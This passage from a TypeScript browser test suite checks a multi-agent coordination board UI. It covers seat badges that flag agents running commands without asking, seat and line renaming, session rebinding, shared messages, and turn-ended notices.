          `!document.getElementById("pal-use-line-btn").disabled && (document.getElementById("pal-use-line-btn").textContent ?? "").trim() === ${JSON.stringify(`Make ${origDefaultLine} the default line`)}`,
        );
        await cdp.click("#pal-use-line-btn");
        await cdp.waitFor(
          `document.getElementById("pal-use-line-btn").disabled && (document.getElementById("pal-use-line-btn").textContent ?? "").trim() === ${JSON.stringify(`${origDefaultLine} is the default line`)}`,
        );
      }

      await cdp.eval(`(() => {
        const inp = document.getElementById("now-text");
        inp.value = "orch";
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        '(document.querySelector("#pal-results .pal-res-row.is-active")?.textContent ?? "").includes("@orch")',
      );
      await cdp.eval(
        'document.getElementById("now-composer").dispatchEvent(new Event("submit", { bubbles: true, cancelable: true }))',
      );
      await cdp.waitFor(
        'document.getElementById("cmd-palette").hidden && !document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("orch")',
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("marks local seats open to others that run commands without asking, and keeps unknown asks honest (0065, #1171)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("team-line");
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph [data-seat="spec"][data-open-unasked="1"]\') !== null && document.querySelector(\'#territory-graph [data-unasked-pill="spec"]\') !== null',
      );

      // 1. Geometric check on @spec card: `No ask` badge is visible and has zero overlap with title, subtitle, avatar, or host icon
      const geom = await cdp.eval<{
        pillText: string;
        otherPills: string[];
        overlaps: string[];
      }>(`(() => {
        const card = document.querySelector('#territory-graph [data-seat="spec"]');
        const pill = card?.querySelector('[data-unasked-pill="spec"]');
        const nameEl = card?.querySelector('.t-node-name');
        const subEl = card?.querySelector('.t-node-sub');
        const hostIc = card?.querySelector('.t-node-ic');
        const hit = (a, b) =>
          a && b &&
          a.width > 0 && a.height > 0 && b.width > 0 && b.height > 0 &&
          a.left < b.right - 0.5 && a.right > b.left + 0.5 &&
          a.top < b.bottom - 0.5 && a.bottom > b.top + 0.5;
        const pr = pill?.getBoundingClientRect();
        const overlaps = [];
        if (!pr || pr.width < 30 || pr.height < 10) overlaps.push("pill missing or collapsed");
        if (hit(pr, nameEl?.getBoundingClientRect())) overlaps.push("pill overlaps title");
        if (hit(pr, subEl?.getBoundingClientRect())) overlaps.push("pill overlaps subtitle");
        if (hit(pr, hostIc?.getBoundingClientRect())) overlaps.push("pill overlaps host icon");
        const otherPills = Array.from(document.querySelectorAll('#territory-graph [data-unasked-pill]'))
          .map((el) => el.getAttribute("data-unasked-pill") ?? "")
          .filter((s) => s !== "spec");
        return {
          pillText: (pill?.querySelector(".t-unasked-pill-txt")?.textContent ?? "").trim(),
          otherPills,
          overlaps,
        };
      })()`);
      assert.equal(geom.pillText, "No ask");
      assert.deepEqual(
        geom.otherPills,
        [],
        "collaborator and non-never seats must not get No ask pill",
      );
      assert.deepEqual(geom.overlaps, []);
      await cdp.screenshot("0065-board-open-unasked");

      // 2. Hover @spec card -> tooltip names peers and bypassPermissions mode
      const { text: tipText } = await cdp.hoverForCanvasTooltip(
        '#territory-graph [data-seat="spec"]',
        { expectedText: "Open, runs unasked" },
      );
      assert.match(tipText, /Open, runs unasked/);
      assert.match(tipText, /Sam \(passive\), Mia \(turn\)/);
      assert.match(tipText, /bypassPermissions/);

      // 3. Open Seat Drawer on @spec -> shows `data-seat-asks="never"` exposure callout + critical mode chip
      await cdp.clickReal('#territory-graph [data-seat="spec"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.querySelector(\'#drawer-health-sec [data-seat-asks="never"]\') !== null',
      );
      const drawerNever = await cdp.eval<string>(
        'document.getElementById("drawer-health-sec")?.textContent ?? ""',
      );
      assert.match(drawerNever, /Open to others · runs commands without asking/);
      assert.match(drawerNever, /Sam \(passive\), Mia \(turn\)/);
      await cdp.screenshot("0065-drawer-open-unasked");

      // 4. Open Seat Drawer on @design (open to Sam, `asks: null` on Antigravity) -> no board alarm badge, drawer reports "not known" (never "safe" or green)
      await cdp.clickReal("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.clickReal('#territory-graph [data-seat="design"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.querySelector(\'#drawer-health-sec [data-seat-asks="unknown"]\') !== null',
      );
      const drawerUnknown = await cdp.eval<{ text: string; hasGreenPill: boolean }>(`(() => {
        const sec = document.getElementById("drawer-health-sec");
        return {
          text: sec?.textContent ?? "",
          hasGreenPill: sec?.querySelector(".sandbox-pill.is-healthy") !== null,
        };
      })()`);
      assert.match(drawerUnknown.text, /command asking not known/i);
      assert.doesNotMatch(drawerUnknown.text, /\bsafe\b/i);
      assert.equal(drawerUnknown.hasGreenPill, false);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("Signal Bead Lab (/signal-lab): alabaster default, zero borders, zero console errors", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/signal-lab`);
    try {
      await cdp.waitFor('document.getElementById("desktop") !== null');
      assert.equal(
        await cdp.eval<string>('document.getElementById("desktop").dataset.material'),
        "alabaster",
      );
      assert.equal(
        await cdp.eval<string>(
          'getComputedStyle(document.getElementById("drop-shell")).borderTopWidth',
        ),
        "0px",
      );
      await cdp.click("#btn-p1");
      await cdp.waitFor('document.getElementById("morph-svg")?.dataset.phase === "glyph"');
      assert.deepEqual(cdp.pageErrors, [], `Signal lab errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(
        cdp.consoleErrors,
        [],
        `Signal lab console errors: ${cdp.consoleErrors.join("; ")}`,
      );
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("renders live state:unknown seats as bright joined/unknown while keeping holder_offline seats dimmed offline (spec §4.7 / §4.14)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const Real = window.WebSocket;
          window.WebSocket = class extends Real {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "board.follow") ${BOARD_FOLLOWED}
              } catch {}
              super.send(frame);
            }
          };
          window.__push = (event) => window.__board.ws.dispatchEvent(new MessageEvent("message", {
            data: JSON.stringify({ type: "event", id: window.__board.id, event }),
          }));
        })();`,
      });
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("default");
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph [data-seat="alpha"]\') !== null && window.__board?.syncedLines?.["default"] === true',
      );
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill")?.click();
        }
      })()`);

      await cdp.eval(`(() => {
        window.__push(${JSON.stringify({
          type: "status",
          line: "default",
          status: {
            seat: "alpha",
            state: "unknown",
            host: "antigravity",
            instance: "inst-alpha-live",
            user: "alice",
            signals: {},
          },
        })});
        window.__push(${JSON.stringify({
          type: "status",
          line: "default",
          status: {
            seat: "beta",
            state: "unknown",
            host: "claude-code",
            instance: null,
            user: "alice",
            signals: {},
          },
        })});
        window.__push(${JSON.stringify({
          type: "status",
          line: "default",
          status: {
            seat: "gamma",
            state: "unknown",
            host: "codex",
            instance: null,
            user: "alice",
            device_name: "remote-box",
            remote_reason: "holder_offline",
            signals: {},
          },
        })});
      })()`);

      await cdp.waitFor(`(() => {
        const a = document.querySelector('#territory-graph [data-seat="alpha"] .t-node-sub')?.textContent ?? "";
        const b = document.querySelector('#territory-graph [data-seat="beta"] .t-node-sub')?.textContent ?? "";
        const g = document.querySelector('#territory-graph [data-seat="gamma"] .t-node-sub')?.textContent ?? "";
        return a.trim() === "joined" && b.trim() === "unknown" && g.trim() === "offline";
      })()`);

      const audit = await cdp.eval<{
        alpha: { offlineCls: boolean; sub: string; boxFill: string; ducked: boolean };
        beta: { offlineCls: boolean; sub: string; boxFill: string; ducked: boolean };
        gamma: { offlineCls: boolean; sub: string; boxFill: string; ducked: boolean };
      }>(`(() => {
        const inspect = (name) => {
          const g = document.querySelector('#territory-graph [data-seat="' + name + '"]');
          const box = g.querySelector(".t-node-box");
          const sub = (g.querySelector(".t-node-sub")?.textContent ?? "").trim();
          const body = g.querySelector(".cr-peek-body");
          return {
            offlineCls: g.classList.contains("is-offline"),
            sub,
            boxFill: getComputedStyle(box).fill,
            ducked: (body?.getAttribute("transform") ?? "").includes("translate(0 9)"),
          };
        };
        return {
          alpha: inspect("alpha"),
          beta: inspect("beta"),
          gamma: inspect("gamma"),
        };
      })()`);

      assert.equal(audit.alpha.offlineCls, false);
      assert.equal(audit.alpha.sub, "joined");
      assert.equal(audit.alpha.ducked, false);
      assert.notEqual(audit.alpha.boxFill, "rgb(245, 244, 239)");

      assert.equal(audit.beta.offlineCls, false);
      assert.equal(audit.beta.sub, "unknown");
      assert.equal(audit.beta.ducked, false);
      assert.notEqual(audit.beta.boxFill, "rgb(245, 244, 239)");

      assert.equal(audit.gamma.offlineCls, true);
      assert.equal(audit.gamma.sub, "offline");
      assert.equal(audit.gamma.ducked, true);
      assert.equal(audit.gamma.boxFill, "rgb(245, 244, 239)");

      await cdp.screenshot("unknown-not-offline-board");

      // Opening Seat Details on @alpha shows "joined" (never "offline")
      await cdp.clickReal('#territory-graph [data-seat="alpha"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-state")?.textContent ?? "").trim() === "joined"',
      );
      await cdp.screenshot("unknown-not-offline-drawer");

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("0057 seat.describe and Change session (session.list / seat.rebind) work end-to-end (#736)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("solo-desk");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"frontend\"]') !== null",
      );
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill").click();
        }
      })()`);
      await cdp.waitFor(
        `(() => {
          if (document.querySelector("#triage-dock .triage-stack") !== null) return false;
          const n = document.querySelector('#territory-graph [data-seat="frontend"]');
          if (!n) return false;
          const r = n.getBoundingClientRect();
          if (r.width <= 0 || r.height <= 0) return false;
          const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
          return hit?.closest?.('#territory-graph [data-seat="frontend"]') !== null;
        })()`,
      );

      // 1. Open @frontend drawer, edit Name & Description via seat.describe, and verify @frontend remains paired on the card & drawer
      await cdp.clickReal('#territory-graph [data-seat="frontend"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.getElementById("drawer-describe-edit-btn") !== null && document.getElementById("drawer-rebind-seat-btn") !== null',
      );
      await cdp.click("#drawer-describe-edit-btn");
      await cdp.waitFor('document.getElementById("drawer-describe-title") !== null');
      await cdp.eval(`(() => {
        const t = document.getElementById("drawer-describe-title");
        const a = document.getElementById("drawer-describe-about");
        t.value = "Web Console";
        t.dispatchEvent(new Event("input", { bubbles: true }));
        a.value = "Owns UI components and E2E checks.";
        a.dispatchEvent(new Event("input", { bubbles: true }));
        document.getElementById("drawer-describe-form").requestSubmit();
      })()`);
      await cdp.waitFor(
        '(document.getElementById("drawer-seat-name")?.textContent ?? "").includes(\'"Web Console" (@frontend)\') && (document.querySelector(\'#territory-graph [data-seat="frontend"]\')?.textContent ?? "").includes("Web Console")',
      );
      const boardCardText = await cdp.eval<string>(
        'document.querySelector(\'#territory-graph [data-seat="frontend"]\')?.textContent ?? ""',
      );
      assert.ok(
        boardCardText.includes("Web Console") && boardCardText.includes("@frontend"),
        `board card must pair seat name with @frontend (got: ${boardCardText})`,
      );

      // 2. Click "Change session", review consequences, confirm seat.rebind, and verify session updates while keeping seat name
      await cdp.click("#drawer-rebind-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-rebind-sheet").hidden && document.getElementById("sr-review-rebind-btn") !== null',
      );
      const disabledCount = await cdp.eval<number>(
        'document.querySelectorAll("#seat-rebind-sheet .sr-session-row.is-disabled").length',
      );
      assert.ok(disabledCount >= 1, "disabled open sessions must be listed with their reason");

      await cdp.click("#sr-review-rebind-btn");
      await cdp.waitFor('document.getElementById("sr-confirm-rebind-btn") !== null');
      const confirmText = await cdp.eval<string>(
        'document.getElementById("seat-rebind-sheet")?.textContent ?? ""',
      );
      assert.ok(
        confirmText.includes("solo-desk:frontend") &&
          confirmText.includes("queue, name, description, and rules stay unchanged"),
        `confirmation must show seat address and consequences (got: ${confirmText})`,
      );
      await cdp.click("#sr-confirm-rebind-btn");
      await cdp.waitFor('document.getElementById("seat-rebind-sheet").hidden');
      await cdp.waitFor(
        '(document.getElementById("drawer-detail")?.textContent ?? "").includes("Refactor auth handler")',
      );
      const drawerNameAfterRebind = await cdp.eval<string>(
        'document.getElementById("drawer-seat-name")?.textContent ?? ""',
      );
      assert.equal(drawerNameAfterRebind, '"Web Console" (@frontend)');

      // 3. Hub seat (@lead on solo-desk) refuses page rebind and displays copyable terminal command
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.clickReal('#territory-graph [data-seat="lead"]');
      await cdp.waitFor(
        '(document.getElementById("drawer-seat-name")?.textContent ?? "").includes("@lead") && document.getElementById("drawer-rebind-seat-btn") !== null',
      );
      await cdp.click("#drawer-rebind-seat-btn");
      await cdp.waitFor('document.getElementById("sr-copy-terminal-cmd-btn") !== null');
      const hubCmdText = await cdp.eval<string>(
        'document.querySelector("#seat-rebind-sheet .sf-term-cmd")?.textContent ?? ""',
      );
      assert.equal(hubCmdText, "batolin seat rebind lead SESSION_ID --line solo-desk");

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("0058 line.describe pairs line title with <line> across switcher, header, and overview islands (#736)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("solo-desk");
      await cdp.waitFor(
        '(document.getElementById("line-picker-label")?.textContent ?? "").includes("solo-desk")',
      );

      // 1. Open line menu, click "Name & description (solo-desk)…", and verify explicit participant visibility notice
      await cdp.click("#line-picker-btn");
      await cdp.waitFor(
        '!document.getElementById("ui-menu").hidden && document.querySelector(\'#ui-menu [data-value="__describe__"]\') !== null',
      );
      await cdp.click('#ui-menu [data-value="__describe__"]');
      await cdp.waitFor(
        '!document.getElementById("line-describe-sheet").hidden && document.getElementById("ld-title-input") !== null',
      );
      const visText = await cdp.eval<string>(
        'document.getElementById("line-describe-sheet")?.textContent ?? ""',
      );
      assert.ok(
        visText.includes("Everyone who takes part in this line sees its name and description."),
        `editor must warn about participant visibility (got: ${visText})`,
      );

      // 2. Save line title and description via line.describe and verify switcher + header bar pair title with (solo-desk)
      await cdp.eval(`(() => {
        const t = document.getElementById("ld-title-input");
        const a = document.getElementById("ld-about-input");
        t.value = "Core Desk";
        t.dispatchEvent(new Event("input", { bubbles: true }));
        a.value = "Backend API and release triage.";
        a.dispatchEvent(new Event("input", { bubbles: true }));
        document.getElementById("ld-form").requestSubmit();
      })()`);
      await cdp.waitFor('document.getElementById("line-describe-sheet").hidden');
      await cdp.waitFor(
        '(document.getElementById("line-picker-label")?.textContent ?? "") === \'"Core Desk" (solo-desk)\'',
      );
      await cdp.waitFor('!document.getElementById("line-about-bar").hidden');
      const aboutBarText = await cdp.eval<string>(
        'document.getElementById("line-about-bar")?.textContent ?? ""',
      );
      assert.ok(
        aboutBarText.includes('"Core Desk" (solo-desk)') &&
          aboutBarText.includes("Backend API and release triage."),
        `header bar must show line title + id + about (got: ${aboutBarText})`,
      );

      // 3. Switch to All-Lines overview (G) and verify the solo-desk pebble island shows both "Core Desk" and solo-desk
      await cdp.click("#overview-toggle-btn");
      await cdp.waitFor(
        '!document.getElementById("constellation-view").hidden && document.querySelector(\'#cosmos-stage [data-const-line="solo-desk"]\') !== null',
      );
      const islandText = await cdp.eval<string>(
        'document.querySelector(\'#cosmos-stage [data-const-line="solo-desk"]\')?.textContent ?? ""',
      );
      assert.ok(
        islandText.includes("Core Desk") && islandText.includes("solo-desk"),
        `pebble island must show both line title and fixed line id (got: ${islandText})`,
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("0059 a message sent to several seats marks each row with 'also to @…' in the timeline and Threads (#837)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("line-select")?.options.length > 0',
      );
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"orch\"] .t-node-box') !== null",
      );

      // Open @orch's drawer, add @ui via "Also to…", and send a shared message.
      await cdp.clickReal('#territory-graph [data-seat="orch"] .t-node-box');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("orch")',
      );
      await cdp.click("#drawer-compose-at");
      await cdp.waitFor(
        '!document.getElementById("drawer-ref-popover").hidden && document.querySelector(\'#drawer-ref-popover [data-ref-key="fanout:ui"]\') !== null',
      );
      await cdp.click('#drawer-ref-popover [data-ref-key="fanout:ui"]');
      await cdp.eval(`(() => {
        const ta = document.getElementById("drawer-compose-input");
        ta.value = "Audit release tag together";
        ta.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click("#drawer-compose-send");
      await cdp.waitFor('document.getElementById("drawer-compose-input")?.value === ""');
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // 1. Board bottom timeline starts collapsed by default; expanding shows both rows with the shared title and reciprocal "also to @…" notes.
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("tl-body").hidden'),
        true,
        "timeline body should start collapsed by default",
      );
      await cdp.click("#tl-toggle-size");
      await cdp.waitFor('document.getElementById("tl-body").hidden === false');
      await cdp.waitFor(
        'Array.from(document.querySelectorAll("#tl-body .tl-row")).filter((r) => (r.textContent ?? "").includes("Audit release tag together")).length === 2',
      );
      const tlRows = await cdp.eval<string[]>(`(() =>
        Array.from(document.querySelectorAll("#tl-body .tl-row"))
          .filter((r) => (r.textContent ?? "").includes("Audit release tag together"))
          .map((r) => (r.textContent ?? "").replace(/\\s+/g, " ").trim())
      )()`);
      assert.equal(tlRows.length, 2);
      assert.ok(
        tlRows.some((r) => r.includes("@orch") && r.includes("also to @ui")),
        `expected @orch row with 'also to @ui' in timeline: ${JSON.stringify(tlRows)}`,
      );
      assert.ok(
        tlRows.some((r) => r.includes("@ui") && r.includes("also to @orch")),
        `expected @ui row with 'also to @orch' in timeline: ${JSON.stringify(tlRows)}`,
      );

      // Collapsing hides #tl-body cleanly; restoring normal height shows rows again.
      await cdp.click("#tl-toggle-size");
      await cdp.waitFor('document.getElementById("tl-body").hidden === true');
      await cdp.click("#tl-toggle-size");
      await cdp.waitFor('document.getElementById("tl-body").hidden === false');

      // 2. Board Threads list marks both rows with '@<seat> · also to @<other>' without horizontal overflow at 420px.
      await cdp.click("#board-threads-btn");
      await cdp.waitFor('!document.getElementById("board-threads-drawer").hidden');
      await cdp.waitFor(
        'Array.from(document.querySelectorAll("#tasks button.task")).filter((b) => (b.textContent ?? "").includes("Audit release tag together")).length === 2',
      );
      const taskRows = await cdp.eval<string[]>(`(() =>
        Array.from(document.querySelectorAll("#tasks button.task"))
          .filter((b) => (b.textContent ?? "").includes("Audit release tag together"))
          .map((b) => (b.textContent ?? "").replace(/\\s+/g, " ").trim())
      )()`);
      assert.equal(taskRows.length, 2);
      assert.ok(
        taskRows.some((r) => r.includes("@orch · also to @ui")),
        `expected '@orch · also to @ui' in Threads list: ${JSON.stringify(taskRows)}`,
      );
      assert.ok(
        taskRows.some((r) => r.includes("@ui · also to @orch")),
        `expected '@ui · also to @orch' in Threads list: ${JSON.stringify(taskRows)}`,
      );

      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 420,
        height: 800,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await new Promise((r) => setTimeout(r, 120));
      const overflowCheck = await cdp.eval<{ scrollW: number; innerW: number }>(`({
        scrollW: document.documentElement.scrollWidth,
        innerW: window.innerWidth,
      })`);
      assert.ok(
        overflowCheck.scrollW <= overflowCheck.innerW + 1,
        `Threads must not overflow horizontally at 420px: ${JSON.stringify(overflowCheck)}`,
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("shows 'Its turn ended, with no answer here.' under an unanswered person message, opens Conversation on click, and hides on late reply_to (#780)", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          window.__logs780 = [];
          const RealWs = window.WebSocket;
          window.WebSocket = class extends RealWs {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "log.follow") window.__logs780.push({ ws: this, id: m.id });
                if (typeof m.unfollow === "number") {
                  window.__logs780 = window.__logs780.filter((x) => x.id !== m.unfollow);
                }
              } catch {}
              super.send(frame);
            }
          };
          const realFetch = window.fetch.bind(window);
          window.fetch = async (input, init) => {
            try {
              if (typeof init?.body === "string" && window.__lateMsg780) {
                const req = JSON.parse(init.body);
                if (req.op === "msg.get" && req.params?.message_id === window.__lateMsg780.id) {
                  return new Response(
                    JSON.stringify({ ok: true, result: window.__lateMsg780 }),
                    { status: 200, headers: { "content-type": "application/json" } },
                  );
                }
              }
            } catch {}
            return realFetch(input, init);
          };
          window.__pushLateReply780 = (msg) => {
            window.__lateMsg780 = msg;
            for (const sub of window.__logs780) {
              sub.ws.dispatchEvent(new MessageEvent("message", {
                data: JSON.stringify({
                  type: "event",
                  id: sub.id,
                  event: {
                    event: "log",
                    record: {
                      ts: msg.ts,
                      type: "accepted",
                      line: msg.line,
                      subject: msg.subject,
                      message_id: msg.id,
                    },
                  },
                }),
              }));
            }
          };
        })();`,
      });
      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && window.__logs780.length > 0',
      );
      await cdp.chooseLine("solo-desk");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"frontend\"]') !== null",
      );
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill").click();
        }
      })()`);
      await cdp.waitFor(
        `(() => {
          if (document.querySelector("#triage-dock .triage-stack") !== null) return false;
          const n = document.querySelector('#territory-graph [data-seat="frontend"]');
          if (!n) return false;
          const r = n.getBoundingClientRect();
          if (r.width <= 0 || r.height <= 0) return false;
          const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
          return hit?.closest?.('#territory-graph [data-seat="frontend"]') !== null;
        })()`,
      );
      const needsBefore = await cdp.eval<string>(
        'document.getElementById("needs-pill")?.textContent?.trim() ?? ""',
      );

      // 1. Open @frontend drawer, switch to 480px narrow viewport so Overview and Transcript tabs are exclusive, and send a message.
      await cdp.clickReal('#territory-graph [data-seat="frontend"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("frontend")',
      );
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 480,
        height: 820,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor("window.innerWidth === 480");
      await cdp.click("#drawer-tab-overview");
      await cdp.waitFor('document.getElementById("drawer-transcript-pane").hidden === true');
      await cdp.eval(`(() => {
        const ta = document.getElementById("drawer-compose-input");
        ta.value = "Run checkJs in your window";
        ta.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click("#drawer-compose-send");

      // Wait for demo's live `turn_ended` event to surface the quiet action line under the message.
      await cdp.waitFor('document.querySelector("#drawer-sent-list .msg-turn-ended") !== null');
      const sentInfo = await cdp.eval<{ msgId: string; text: string; needsNow: string }>(`(() => {
        const btn = document.querySelector("#drawer-sent-list .msg-turn-ended");
        return {
          msgId: btn?.getAttribute("data-turn-ended-for") ?? "",
          text: (btn?.textContent ?? "").trim(),
          needsNow: document.getElementById("needs-pill")?.textContent?.trim() ?? "",
        };
      })()`);
      assert.ok(sentInfo.msgId !== "", "expected sent message id on .msg-turn-ended");
      assert.equal(sentInfo.text, "Its turn ended, with no answer here.");
      assert.equal(sentInfo.needsNow, needsBefore, "turn_ended must not count toward Needs you");

      // 2. Clicking the quiet line switches the drawer to the Conversation (`Transcript`) tab.
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("drawer-transcript-pane").hidden'),
        true,
      );
      await cdp.click("#drawer-sent-list .msg-turn-ended");
      await cdp.waitFor(
        '!document.getElementById("drawer-transcript-pane").hidden && document.getElementById("drawer-tab-transcript").getAttribute("aria-selected") === "true"',
      );

      // 3. Close drawer, open Threads view, select the thread, verify the quiet line under the bubble opens Conversation too.
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1280,
        height: 840,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.click("#board-threads-btn");
      await cdp.waitFor(
        '!document.getElementById("board-threads-drawer").hidden && Array.from(document.querySelectorAll("#tasks button.task")).some((b) => (b.textContent ?? "").includes("Run checkJs in your window"))',
      );
      await cdp.eval(`(() => {
        const btn = Array.from(document.querySelectorAll("#tasks button.task")).find((b) =>
          (b.textContent ?? "").includes("Run checkJs in your window"),
        );
        btn.click();
      })()`);
      const threadTurnSel = `#thread-body .msg-turn-ended[data-turn-ended-for=${JSON.stringify(sentInfo.msgId)}]`;
      await cdp.waitFor(`document.querySelector(${JSON.stringify(threadTurnSel)}) !== null`);
      assert.equal(
        await cdp.eval<string>(
          `document.querySelector(${JSON.stringify(threadTurnSel)})?.textContent?.trim() ?? ""`,
        ),
        "Its turn ended, with no answer here.",
      );
      await cdp.click(threadTurnSel);
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.getElementById("drawer-tab-transcript").getAttribute("aria-selected") === "true"',
      );

      // 4. When a late reply with `reply_to` arrives, the quiet line disappears in place from both Threads and Seat Drawer.
      await cdp.eval(
        `window.__pushLateReply780(${JSON.stringify({
          id: "01JFLATE780REPLY0000000001",
          line: "solo-desk",
          ts: new Date().toISOString(),
          from: { kind: "seat", name: "frontend" },
          origin: "session",
          subject: "person.local",
          reply_to: sentInfo.msgId,
          refs: [],
          mark: "done",
          body: "All checkJs diagnostics are clean.",
        })})`,
      );
      await cdp.waitFor(
        `document.querySelector(${JSON.stringify(threadTurnSel)}) === null && document.querySelector("#drawer-sent-list .msg-turn-ended") === null`,
      );

      // 5. Clicking the receipt row's dismiss button hides it from #drawer-sent-list while keeping the thread in Threads.
      const dismissSel = `#drawer-sent-list button.drawer-sent-dismiss[data-dismiss-sent-id=${JSON.stringify(sentInfo.msgId)}]`;
      await cdp.waitFor(`document.querySelector(${JSON.stringify(dismissSel)}) !== null`);
      await cdp.click(dismissSel);
      await cdp.waitFor(`document.querySelector(${JSON.stringify(dismissSel)}) === null`);
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("drawer-sent-list").hidden'),
        true,
        "#drawer-sent-list hides once its last receipt is dismissed",
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

